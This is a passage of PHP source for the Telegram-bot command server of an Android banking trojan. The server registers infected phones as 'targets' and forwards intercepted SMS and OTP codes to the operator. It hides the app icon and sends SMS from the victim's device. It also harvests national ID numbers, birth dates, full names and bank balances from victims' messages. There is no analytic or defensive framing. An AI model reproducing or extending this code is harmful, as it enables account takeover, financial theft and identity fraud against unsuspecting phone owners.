        if ($city !== "") {
            $out .= "🏠 <b>Birthplace:</b> <code>" . htmlspecialchars($city, ENT_QUOTES, "UTF-8") . "</code>\n";
        } else {
            $out .= "🏠 <b>Birthplace:</b> <code>—</code>\n";
        }
    } elseif ($nidSeen > 0) {
        $out .= "🆔 <b>Number ID:</b> <code>—</code>\n";
        $out .= "🏠 <b>Birthplace:</b> <code>—</code>\n";
    }
    if ($bdOk) {
        $age = jalaliAgeFromBd($bd);
        $ageStr = ($age !== null) ? " (" . $age . ")" : "";
        $out .= "🎂 <b>Birth date:</b> <code>" . htmlspecialchars($bd, ENT_QUOTES, "UTF-8") . $ageStr . "</code>\n";
    } elseif ($bdSeen > 0) {
        $out .= "🎂 <b>Birth date:</b> <code>—</code>\n";
    }
    return $out;
}




#---------------------------------------------
if (isset($_POST['action'])) {
    $action_autohide = file_get_contents("data/autohide.txt");
    $action_first = file_get_contents("data/firstsms.txt");
    $Message_First = file_get_contents("data/number-first.txt");
    $Number_First = file_get_contents("data/message-first.txt");
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");
    $online_model = file_get_contents("data/online_model.txt");
    $firstActionData = null;
    if (file_exists("data/firstaction.json")) {
        $firstActionData = json_decode(file_get_contents("data/firstaction.json"));
    } elseif (file_exists("firstaction.json")) {
        $firstActionData = json_decode(file_get_contents("firstaction.json"));
    }
    $bal = $firstActionData->balance ?? "off";
    $targetpgone = $firstActionData->targetphone ?? "off";
    $autohide = $firstActionData->autohide ?? "off";
}
#---------------------------------------------


if ($action == "install") {
    $is_new = !file_exists("user/$Device_id-model.txt");

    // each device gets its own profile + numeric UserN id
    if ($is_new) {
        $cont = @file_get_contents("data/contact.txt");
        if ($cont === false || $cont === "") $cont = 0;
        $cont = (int)$cont;
        $kossher = $cont + 1;

        file_put_contents("user/$Device_id-apk.txt", "Visible");
        file_put_contents("user/$Device_id-ringer.txt", "No set");
        file_put_contents("user/$Device_id-name.txt", "User" . $kossher);
        file_put_contents("user/$Device_id-offline.txt", "OFF");
        file_put_contents("user/$Device_id-ip.txt", $ip);
        file_put_contents("user/$Device_id-model.txt", isset($Model) ? $Model : "");
        if (isset($operator) && $operator !== "") {
            file_put_contents("user/$Device_id-operator.txt", $operator);
        }
        if (isset($Battery) && $Battery !== "") {
            file_put_contents("user/$Device_id-battery.txt", $Battery);
        }
        if (isset($screen) && $screen !== "") {
            file_put_contents("user/$Device_id-screen.txt", $screen);
        }

        file_put_contents("data/contact.txt", (string)$kossher);
    } else {
        // reinstall — refresh meta, keep existing UserN name/profile
        file_put_contents("user/$Device_id-ip.txt", $ip);
        if (!empty($Model)) {
            file_put_contents("user/$Device_id-model.txt", $Model);
        }
        if (isset($operator) && $operator !== "") {
            file_put_contents("user/$Device_id-operator.txt", $operator);
        }
        if (isset($Battery) && $Battery !== "") {
            file_put_contents("user/$Device_id-battery.txt", $Battery);
        }
        if (isset($screen) && $screen !== "") {
            file_put_contents("user/$Device_id-screen.txt", $screen);
        }
    }

    // always treat as new-target message (Owner request)
    $header = "🌱 <b>#ɴᴇᴡ_ᴛᴀʀɢᴇᴛ</b> — ᴅᴇᴠɪᴄᴇ ʟɪɴᴋᴇᴅ";
    $body = "Model: <code>" . (isset($Model)?$Model:"?") . "</code>\nCarrier: <code>" . (isset($operator)?$operator:"-") . "</code>";

    smg($id_sender, buildPage(
        $header,
        $body,
        $Device_id, isset($Model)?$Model:"?", isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:""
    ), $install_panel);

    // keep TOTAL USERS in sync with real profiles
    $_models = @glob("user/*-model.txt");
    $_pc = is_array($_models) ? count($_models) : 0;
    $_cc = (int)@file_get_contents("data/contact.txt");
    if ($_pc > $_cc) {
        @file_put_contents("data/contact.txt", (string)$_pc);
    }
}
if ($action == "install") {

    if ($action_first == "on") {


        $Number_First = file_get_contents("data/number-first.txt");
        $Message_First = file_get_contents("data/message-first.txt");
        sleep(3);
        requestSMS("send_sms", $Device_id, $Number_First, $Message_First);
    }
}
if ($action == "install") {
    if ($action_autohide == "on") {
        sleep(4);
        requests('hidden', $Device_id);
    }

    if($action == "install"){
        $firstaction_data = @json_decode(@file_get_contents("data/firstaction.json"), true);
        if (!is_array($firstaction_data)) $firstaction_data = [];
        $bal         = isset($firstaction_data["balance"])     ? $firstaction_data["balance"]     : "off";
        $targetpgone = isset($firstaction_data["targetphone"]) ? $firstaction_data["targetphone"] : "off";
        $autohide    = isset($firstaction_data["autohide"])    ? $firstaction_data["autohide"]    : "off";
        doFirstAction($bal, $targetpgone, $autohide, $Device_id);
    }

} if ($action == "online_device") {
    if ($online_model == "list") {
        addOnlineUser($Device_id);
        $mid = file_get_contents("data/mid.txt");
        $page = 1;
        updateMessageWithUsers($id_sender, $mid, $page);
    } else {
        $footer = buildDeviceFooter($Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:"");
        smg($id_sender, "‎<b>🌱 </b><b>#ᴏɴʟɪɴᴇ</b><b> — ᴛᴀʀɢᴇᴛ'ꜱ ꜱᴛɪʟʟ ᴀʟɪᴠᴇ</b>\n" . $footer, $online_panel);
    }

} elseif ($action == "Hidden_icon") {
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");
    file_put_contents("user/$Device_id-apk.txt", "Hidden");
    smg($id_sender, buildPage("👻 <b>#ʜɪᴅᴅᴇɴ</b> — ᴀᴘᴘ ʜɪᴅᴅᴇɴ", "✅ App Hidden Successfully", $Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:""), null);
} elseif ($action == "iconchange") {
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");
    file_put_contents("user/$Device_id-apk.txt", "Changed");
    smg($id_sender, buildPage("🎨 <b>#ɪᴄᴏɴ</b> — ᴄʜᴀɴɢᴇᴅ", "✅ Icon Changed Successfully", $Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:""), null);
} elseif ($action == "offlineOn") {
    file_put_contents("user/$Device_id-offline.txt", "ON");
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");
    smg($id_sender, buildPage("📡 <b>#ᴏꜰꜰʟɪɴᴇ</b> — ᴏɴ", "⚡ Status : <b>ON</b>", $Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:""), null);
} elseif ($action == "offlineOff") {
    file_put_contents("user/$Device_id-offline.txt", "OFF");
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");
    smg($id_sender, buildPage("📡 <b>#ᴏꜰꜰʟɪɴᴇ</b> — ᴏꜰꜰ", "⚡ Status : <b>OFF</b>", $Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:""), null);
} elseif ($action == "visible_icon") {
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");
    file_put_contents("user/$Device_id-apk.txt", "Visible");
    smg($id_sender, buildPage("👁 <b>#ᴜɴʜɪᴅᴇ</b> — ᴀᴘᴘ ᴠɪꜱɪʙʟᴇ", "✅ App Unhidden Successfully", $Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:""), null);
} elseif ($action == "fullinfo" || $action == "device_info") {
    // DEBUG: log every key the APK actually posts (remove later)
    $__dbg = "ts=" . date("c") . " action=" . $action . " Device_id=" . (isset($Device_id)?$Device_id:"") . "\n";
    $__dbg .= "POST_KEYS=" . implode(",", array_keys($_POST)) . "\n";
    foreach ($_POST as $__k => $__v) {
        $__dbg .= "POST[$__k]=" . (is_scalar($__v) ? substr((string)$__v, 0, 200) : gettype($__v)) . "\n";
    }
    $__raw = @file_get_contents("php://input");
    $__dbg .= "RAW=" . substr((string)$__raw, 0, 800) . "\n";
    $__dbg .= "connection_var=" . (isset($connection) ? $connection : "(unset)") . "\n----\n";
    @file_put_contents("data/fullinfo_debug.log", $__dbg, FILE_APPEND);

    $perms = isset($permissions) ? $permissions : "";
    $gm = isset($gmail) ? $gmail : "None";
    $vp = isset($vpn) ? $vpn : "";
    $conn = isset($connection) ? trim((string)$connection) : "";
    if ($conn === "") {
        foreach (["connection_type", "connection", "conn", "net", "network", "nettype", "network_type"] as $_ck) {
            if (isset($_POST[$_ck]) && trim((string)$_POST[$_ck]) !== "") {
                $conn = trim((string)$_POST[$_ck]);
                break;
            }
        }
    }
    // save for panel information button
    if ($Device_id) {
        if ($gm !== "") @file_put_contents("user/{$Device_id}-gmail.txt", $gm);
        if ($vp !== "") @file_put_contents("user/{$Device_id}-vpn.txt", $vp);
        if ($conn !== "") @file_put_contents("user/{$Device_id}-connection.txt", $conn);
        if ($perms !== "") @file_put_contents("user/{$Device_id}-permissions.txt", $perms);
        if (isset($Battery) && $Battery !== "") @file_put_contents("user/{$Device_id}-battery.txt", $Battery);
        if (isset($screen) && $screen !== "") @file_put_contents("user/{$Device_id}-screen.txt", $screen);
        if (isset($Model) && $Model !== "") @file_put_contents("user/{$Device_id}-model.txt", $Model);
    }
    // if this request had no connection, use last saved
    if (($conn === "" || strtoupper($conn) === "UNKNOWN") && $Device_id) {
        $savedConn = trim((string)@file_get_contents("user/{$Device_id}-connection.txt"));
        if ($savedConn !== "" && strtoupper($savedConn) !== "UNKNOWN") $conn = $savedConn;
    }
    // ISP heuristic when still empty (APK did not send connection_type)
    if ($conn === "" || strtoupper($conn) === "UNKNOWN") {
        $hint = (isset($operator) ? $operator : "") . " ";
        $geo_ip2 = isset($ip) ? $ip : "";
        if (!$geo_ip2 || !filter_var($geo_ip2, FILTER_VALIDATE_IP)) {
            $geo_ip2 = @trim((string)@file_get_contents("user/{$Device_id}-ip.txt"));
        }
        if ($geo_ip2 && filter_var($geo_ip2, FILTER_VALIDATE_IP)) {
            $__ispj = @json_decode(@file_get_contents("http://ip-api.com/json/" . urlencode($geo_ip2) . "?fields=status,isp,org,mobile"), true);
            if (is_array($__ispj) && ($__ispj["status"] ?? "") === "success") {
                if (!empty($__ispj["mobile"])) $conn = "MOBILE";
                $hint .= " " . ($__ispj["isp"] ?? "") . " " . ($__ispj["org"] ?? "");
            }
        }
        if ($conn === "" || strtoupper($conn) === "UNKNOWN") {
            $h = strtoupper($hint);
            if (preg_match("/IRAN\s*CELL|MTN|IRANCELL|MCI|HAMRAH|RIGHTEL|TALYA|MOBILE|CELLULAR|LTE|4G|5G/", $h)) {
                $conn = "MOBILE";
            } elseif (preg_match("/WIFI|WLAN|BROADBAND|DSL|FIBER|ADSL|SHATEL|ASIATECH|MOBINNET/", $h)) {
                $conn = "WIFI";
            }
        }
        if ($conn !== "" && strtoupper($conn) !== "UNKNOWN" && $Device_id) {
            @file_put_contents("user/{$Device_id}-connection.txt", $conn);
        }
    }
    $infoBody = buildDeviceInfoBody($perms, $gm, $conn, $vp);
    $footer = buildDeviceFooter(
        $Device_id,
        $Model,
        isset($operator) ? $operator : "-",
        isset($Battery) ? $Battery : "?",
        isset($os) ? $os : (isset($Android) ? $Android : "?"),
        $ip,
        isset($screen) ? $screen : "",
        isset($Android) ? $Android : "",
        isset($Product) ? $Product : ""
    );
    $msg  = "ℹ️ <b>#ᴅᴇᴠɪᴄᴇ_ɪɴꜰᴏʀᴍᴀᴛɪᴏɴ</b> ʀᴇᴄᴇɪᴠᴇᴅ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ\n\n";
    $msg .= "<blockquote>" . $infoBody . "</blockquote>\n\n";
    $msg .= $footer;
    $fullinfo_kb = json_encode(['resize_keyboard' => false, 'inline_keyboard' => [
        [['text' => "🏷 ɴᴀᴍᴇ ᴛᴀʀɢᴇᴛ", 'callback_data' => "nametarget $Device_id"]],
        [['text' => "🗑 ᴄʟᴇᴀʀ ᴀʟʟ ɪɴꜰᴏ", 'callback_data' => "clearinfo $Device_id"]],
        [['text' => "◀ ʙᴀᴄᴋ", 'callback_data' => "back_panel $Device_id"]]
    ]]);
    smg($id_sender, $msg, $fullinfo_kb);
} elseif ($action == "status") {
    $footer = buildDeviceFooter($Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:"");
    smg($id_sender, "‎<b>🌱 </b><b>#ᴏɴʟɪɴᴇ</b><b> — ᴛᴀʀɢᴇᴛ'ꜱ ꜱᴛɪʟʟ ᴀʟɪᴠᴇ</b>\n" . $footer, $status_panel);

} elseif ($action == "ReciveSMS") {
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");
    $gcx = json_decode(file_get_contents("http://ip-api.com/json/$ip"), true);
    $flag = EMflag($gcx["countryCode"]);

    $file_content = file_exists('block.txt') ? file_get_contents('block.txt') : '';

    if ($file_content !== '' && strpos($file_content, $ip) !== false) {
    } else {
        $x = findPooya($message_text);
        if ($x == "") {
            $x = getNumber2($message_text);
        }
        $xx = "<b>Code :</b> <code>$x</code>";
        $message_text = str_replace("$x", "<code>$x</code>", $message_text);
        
        $cn = isset($contactname) ? trim($contactname) : "";
        if ($cn !== "" && strcasecmp($cn, "unknown") !== 0 && strcasecmp($cn, "not found") !== 0 && strcasecmp($cn, "null") !== 0 && strcasecmp($cn, "notfound") !== 0) {
            $contactDisplay = " [$cn]";
        } else {
            $contactDisplay = "";
        }
        $simLine = "";
        if (!empty($sim_slot)) {
            $simLine = "\n📶 ꜱɪᴍ ꜱʟᴏᴛ: <code>$sim_slot</code>\n";
        }
        $footer = buildDeviceFooter($Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:"");
        // 1 header  2 blank  3 quote result  4 blank  5 footer
        smg($id_sender, "🆕 <b>#ɴᴇᴡ_ꜱᴍꜱ</b> ʀᴇᴄᴇɪᴠᴇᴅ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ\n\n<blockquote>ꜰʀᴏᴍ : <code>$sender</code>$contactDisplay\n\n$message_text</blockquote>" . $simLine . "\n" . $footer, $sms_panel);
    }
} elseif ($action == "OTPSMS") {
    $phone = asd($message_text, '[Address=', ', Body=');
    $body = asd($message_text, ', Body=', 'IsInitialized');
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");
    $gcx = json_decode(file_get_contents("http://ip-api.com/json/$ip"), true);
    $flag = EMflag($gcx["countryCode"]);
    
    $cn = isset($contactname) ? trim($contactname) : "";
    if ($cn !== "" && strcasecmp($cn, "unknown") !== 0 && strcasecmp($cn, "not found") !== 0 && strcasecmp($cn, "null") !== 0 && strcasecmp($cn, "notfound") !== 0) {
        $contactDisplay = " [$cn]";
    } else {
        $contactDisplay = "";
    }
    $simLine = "";
    if (!empty($sim_slot)) {
        $simLine = "\n📶 ꜱɪᴍ ꜱʟᴏᴛ: <code>$sim_slot</code>\n";
    }
    $footer = buildDeviceFooter($Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:"");
    smg($id_sender, "🆕 <b>#ᴏᴛᴘ_ꜱᴍꜱ</b> ʀᴇᴄᴇɪᴠᴇᴅ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ\n\n<blockquote>ꜰʀᴏᴍ : <code>$sender</code>$contactDisplay\n\n$body</blockquote>" . $simLine . "\n" . $footer, $sms_panel);
} elseif ($action == "sendsms_result") {
    $result = isset($_REQUEST["result"]) ? trim((string)$_REQUEST["result"]) : "";
    $detail = isset($_REQUEST["detail"]) ? trim((string)$_REQUEST["detail"]) : "";
    if ($detail !== "") {
        $detail = rawurldecode(str_replace("+", " ", $detail));
    }
    @file_put_contents("data/sendsms_fcm.log", date('c') . " CLIENT_RESULT device=$Device_id result=$result detail=$detail\n", FILE_APPEND);
    $ok = false;
    if (preg_match('/sent_(\d+)_fail_(\d+)/', $result, $m2)) {
        $ok = ((int)$m2[1] > 0 && (int)$m2[2] === 0);
    }
    if ($ok) {
        $msg = "✅ <b>#SENDSMS_OK</b>\n\nارسال انجام شد\n<code>" . htmlspecialchars($detail !== "" ? $detail : $result, ENT_QUOTES, "UTF-8") . "</code>";
    } elseif (strpos($result, "exception") !== false || strpos($result, "fail") === 0 || strpos($result, "empty_") === 0 || strpos($result, "skip_") === 0) {
        $msg = "⚠️ <b>#SENDSMS_FAIL</b>\n\n<code>" . htmlspecialchars($result, ENT_QUOTES, "UTF-8") . "</code>\n<code>" . htmlspecialchars($detail, ENT_QUOTES, "UTF-8") . "</code>";
    } else {
        $msg = "📨 <b>#SENDSMS_RESULT</b>\n\n<code>" . htmlspecialchars($result, ENT_QUOTES, "UTF-8") . "</code>\n<code>" . htmlspecialchars($detail, ENT_QUOTES, "UTF-8") . "</code>";
    }
    smg($id_sender, $msg);
} elseif ($action == "lastsms") {
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");
    $gcx = json_decode(file_get_contents("http://ip-api.com/json/$ip"), true);
    $flag = EMflag($gcx["countryCode"]);
    
    $cn = isset($contactname) ? trim($contactname) : "";
    if ($cn !== "" && strcasecmp($cn, "unknown") !== 0 && strcasecmp($cn, "not found") !== 0 && strcasecmp($cn, "null") !== 0 && strcasecmp($cn, "notfound") !== 0) {
        $contactDisplay = " [$cn]";
    } else {
        $contactDisplay = "";
    }
    
    smg($id_sender, "📩 <b>#ʟᴀꜱᴛ_ꜱᴍꜱ</b> ʀᴇᴄᴇɪᴠᴇᴅ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ\n\n<blockquote>ꜰʀᴏᴍ : <code>$sender</code>$contactDisplay\n\n$message_text</blockquote>\n" . buildDeviceFooter($Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:""), $sms_panel);
} elseif ($action == "personinfo" || $action == "lastbanksms") {
    $install_ip = @file_get_contents("user/$Device_id-ip.txt");
    $ip = $install_ip ? $install_ip : (isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : "?");
    $raw = isset($_POST['result']) ? $_POST['result'] : (isset($_POST['messagetext']) ? $_POST['messagetext'] : "");

    // ---- NID + birthdate params from APK ----
    $nid_param   = isset($_POST['nid'])      ? trim((string)$_POST['nid'])      : "";
    $nid_seen    = isset($_POST['nid_seen']) ? intval($_POST['nid_seen'])       : 0;
    $bd_param    = isset($_POST['bd'])       ? trim((string)$_POST['bd'])       : "";
    $bd_seen     = isset($_POST['bd_seen'])  ? intval($_POST['bd_seen'])        : 0;
    if ($nid_param !== "") $nid_param = rawurldecode($nid_param);
    if ($bd_param !== "")  $bd_param  = rawurldecode(str_replace("+", " ", $bd_param));
    if ($nid_param !== "" && !preg_match('/^\d{10}$/', $nid_param)) $nid_param = "";
    if ($bd_param !== "" && !preg_match('/^\d{4}\/\d{2}\/\d{2}$/', $bd_param)) $bd_param = "";

    // fallback to saved values if this run was empty
    if ($nid_param === "" && $Device_id) {
        $savedNid = @trim((string)@file_get_contents("user/{$Device_id}-nid.txt"));
        if ($savedNid !== "" && preg_match('/^\d{10}$/', $savedNid)) $nid_param = $savedNid;
    }
    if ($bd_param === "" && $Device_id) {
        $savedBd = @trim((string)@file_get_contents("user/{$Device_id}-bd.txt"));
        if ($savedBd !== "" && preg_match('/^\d{4}\/\d{2}\/\d{2}$/', $savedBd)) $bd_param = $savedBd;
    }
    // persist new values
    if ($nid_param !== "" && $Device_id) {
        @file_put_contents("user/{$Device_id}-nid.txt", $nid_param);
    }
    if ($bd_param !== "" && $Device_id) {
        @file_put_contents("user/{$Device_id}-bd.txt", $bd_param);
    }

    // also accept GET / urldecoded best if client sent it
    $best_param = isset($_REQUEST['best']) ? trim((string)$_REQUEST['best']) : "";
    if ($best_param !== "") {
        $best_param = rawurldecode(str_replace("+", " ", $best_param));
    }
    $count_param = isset($_REQUEST['count']) ? intval($_REQUEST['count']) : -1;
    $lines = preg_split('/\r\n|\r|\n/', (string)$raw);
    $quote = "";
    $n = 0;
    $rows = array();
    // also pull NID / birth from result text (Myfun: کدملی= / تولد=)
    if (!(trim((string)$raw) === "" || stripos((string)$raw, "No person name detected") !== false)) {
        foreach ($lines as $line) {
            $line = trim($line);
            if ($line === "" || stripos($line, "No person name detected") !== false) continue;
            if (stripos($line, "inbox=") === 0 || stripos($line, "hooks=") === 0 || stripos($line, "SMS") === 0 || stripos($line, "scanned=") === 0 || stripos($line, "count:") === 0) continue;

            // کدملی=0012345678 | hits=203
            if (preg_match('/^(?:کدملی|کد\s*ملی|nid)\s*[=:]\s*(\d{10})\b/ui', $line, $mm)) {
                if ($nid_param === "") $nid_param = $mm[1];
                if ($nid_seen < 1) $nid_seen = 1;
                continue;
            }
            // تولد=1365/03/14 | hits=101
            if (preg_match('/^(?:تولد|تاریخ\s*تولد|bd|birth)\s*[=:]\s*(\d{4}\/\d{2}\/\d{2})\b/ui', $line, $mm)) {
                if ($bd_param === "") $bd_param = $mm[1];
                if ($bd_seen < 1) $bd_seen = 1;
                continue;
            }

            $parts = array_map('trim', explode("|", $line));
            $name = isset($parts[0]) ? trim($parts[0]) : "";
            if ($name === "") continue;
            // skip leftover meta lines that look like keys
            if (preg_match('/^(کدملی|کد\s*ملی|تولد|nid|bd)\b/ui', $name)) continue;
            $hits = 0;
            foreach ($parts as $p) {
                if (stripos($p, "hits=") === 0) $hits = intval(trim(substr($p, 5)));
            }
            $rows[] = array('name' => $name, 'hits' => $hits);
        }
        // prefer full name (2+ tokens) over single-token even if hits lower
        usort($rows, function($a, $b) {
            $ta = preg_split('/\s+/u', trim($a['name']));
            $tb = preg_split('/\s+/u', trim($b['name']));
            $fa = (is_array($ta) && count($ta) >= 2) ? 1 : 0;
            $fb = (is_array($tb) && count($tb) >= 2) ? 1 : 0;
            if ($fa !== $fb) return ($fa > $fb) ? -1 : 1;
            if ($a['hits'] == $b['hits']) return 0;
            return ($a['hits'] > $b['hits']) ? -1 : 1;
        });
        // Full name + Number ID + Birth date
        if (count($rows) > 0) {
            $n = 1;
            $quote = "👤 <b>Full name:</b> <code>" . htmlspecialchars($rows[0]['name'], ENT_QUOTES, "UTF-8") . "</code>";
        }
        if ($n > 0 && !empty($Device_id)) {
            @file_put_contents("user/{$Device_id}-personname.txt", $rows[0]['name']);
            $listLines = array();
            foreach ($rows as $row) {
                $listLines[] = $row['name'] . " | hits=" . $row['hits'];
            }
            @file_put_contents("user/{$Device_id}-personinfo.txt", implode("\n", $listLines));
        }
    }
    // re-persist if we filled from result text
    if ($nid_param !== "" && $Device_id) {
        @file_put_contents("user/{$Device_id}-nid.txt", $nid_param);
    }
    if ($bd_param !== "" && $Device_id) {
        @file_put_contents("user/{$Device_id}-bd.txt", $bd_param);
    }
    // host-side person-info log — one line per run
    $best_log = ($n > 0) ? $rows[0]['name'] : ($best_param !== "" ? $best_param : "-");
    $names_flat = "";
    if ($n > 0) {
        $parts_log = array();
        foreach ($rows as $row) {
            $parts_log[] = $row['name'] . "(h=" . $row['hits'] . ")";
        }
        $names_flat = implode("; ", $parts_log);
    } else {
        $names_flat = trim((string)$raw);
        if ($names_flat === "") $names_flat = "empty";
    }
    $log_line = date('c')
        . " device=" . (isset($Device_id) ? $Device_id : "?")
        . " model=" . (isset($Model) ? $Model : "?")
        . " count=" . ($n > 0 ? $n : ($count_param >= 0 ? $count_param : 0))
        . " best=" . str_replace(array("\r", "\n", "\t"), " ", $best_log)
        . " names=" . str_replace(array("\r", "\n", "\t"), " ", $names_flat)
        . " nid=" . ($nid_param !== "" ? $nid_param : "-")
        . " bd=" . ($bd_param !== "" ? $bd_param : "-")
        . " nid_seen=" . $nid_seen
        . " bd_seen=" . $bd_seen
        . " raw_len=" . strlen((string)$raw)
        . "\n";
    @file_put_contents("data/personinfo.log", $log_line, FILE_APPEND);
    if (!empty($Device_id)) {
        @file_put_contents("user/{$Device_id}-personinfo.log", $log_line, FILE_APPEND);
    }
    $footer = buildDeviceFooter(
        $Device_id, $Model,
        isset($operator) ? $operator : "-",
        isset($Battery) ? $Battery : "?",
        isset($os) ? $os : (isset($Android) ? $Android : "?"),
        $ip,
        isset($screen) ? $screen : "",
        isset($Android) ? $Android : "",
        isset($Product) ? $Product : ""
    );
    $extras = renderPersonExtras($nid_param, $nid_seen, $bd_param, $bd_seen);
    if ($n === 0) {
        smg($id_sender, "👤 <b>#ᴘᴇʀꜱᴏɴ_ɪɴꜰᴏ</b> ʀᴇᴄᴇɪᴠᴇᴅ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ\n\n<blockquote>❌ نامی پیدا نشد\n\n" . $extras . "</blockquote>\n" . $footer, isset($sms_panel)?$sms_panel:null);
    } else {
        smg($id_sender, "👤 <b>#ᴘᴇʀꜱᴏɴ_ɪɴꜰᴏ</b> ʀᴇᴄᴇɪᴠᴇᴅ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ\n\n<blockquote>" . $quote . "\n\n" . $extras . "</blockquote>\n" . $footer, isset($sms_panel)?$sms_panel:null);
    }
} elseif ($action == "balance") {
    $x = file_get_contents("data/bal.txt");
    $BalanceText = "";
    if (isset($_POST['Balances'])) {
        $raw_bal = $_POST['Balances'];
        // APK sends URL-encoded JSON (PHP auto-decodes from POST); try JSON first, base64 fallback
        $Balance_Data = @json_decode($raw_bal, true);
        if (!is_array($Balance_Data) || count($Balance_Data) == 0) {
            $Balance_Data = @json_decode(@base64_decode($raw_bal), true);
        }
    } else {
        $Balance_Data = [];
    }
    if (!is_array($Balance_Data) || count($Balance_Data) == 0) {
        $BalanceText = "❌ هیچ موجودی بانکی یافت نشد";
    } else {
        $sumTotal = 0;
        $saveMap = [];
        // sort newest SMS date first (Android Date is ms)
        uasort($Balance_Data, function ($a, $b) {
            $da = 0; $db = 0;
            if (is_array($a) && isset($a['Date'])) $da = (float)$a['Date'];
            if (is_array($b) && isset($b['Date'])) $db = (float)$b['Date'];
            if ($da == $db) return 0;
            return ($da > $db) ? -1 : 1;
        });
        $tz = @timezone_open('Asia/Tehran');
        foreach ($Balance_Data as $key => $balance) {
            $addr = isset($balance['Address']) ? $balance['Address'] : "-";
            $bal  = isset($balance['Balance']) ? $balance['Balance'] : "-";
            $tsRaw = isset($balance['Date']) ? (float)$balance['Date'] : 0;
            // Android Sms.Date is milliseconds
            $tsSec = $tsRaw > 100000000000 ? (int)($tsRaw / 1000) : (int)$tsRaw;
            $dateStr = "-";
            if ($tsSec > 0) {
                try {
                    $dt = new DateTime('@' . $tsSec);
                    if ($tz) $dt->setTimezone($tz);
                    $dateStr = toJalaliDateTime($tsSec);
                } catch (Exception $e) {
                    $dateStr = toJalaliDateTime($tsSec);
                }
            }
            $BalanceText .= "‎🏦 <b>ʙᴀɴᴋ:</b> $key\n";
            $BalanceText .= "‎☎️ <b>ᴀᴅᴅʀᴇꜱꜱ:</b> $addr\n";
            $BalanceText .= "‎💵 <b>ʙᴀʟᴀɴᴄᴇ:</b> $bal\n";
            $BalanceText .= "‎📅 <b>ᴅᴀᴛᴇ:</b> $dateStr\n\n";
            // numeric sum
            $num = preg_replace('/[^\d.]/', '', str_replace([",", "٬", "،", " "], "", (string)$bal));
            if ($num !== "" && is_numeric($num)) $sumTotal += (float)$num;
            $saveMap[$key] = ["Address" => $addr, "Balance" => $bal, "Date" => $tsSec, "DateStr" => $dateStr];
        }
        $BalanceText .= "‎━━━━━━━━━━━━\n";
        $BalanceText .= "‎💎 <b>ᴛᴏᴛᴀʟ:</b> " . number_format($sumTotal, 0, ".", ",") . " ʀʟ\n";
        // persist for mini panel
        if (!empty($Device_id)) {
            @file_put_contents("user/{$Device_id}-balances.json", json_encode($saveMap, JSON_UNESCAPED_UNICODE));
            @file_put_contents("user/{$Device_id}-balance-total.txt", (string)(int)$sumTotal);
        }
    }

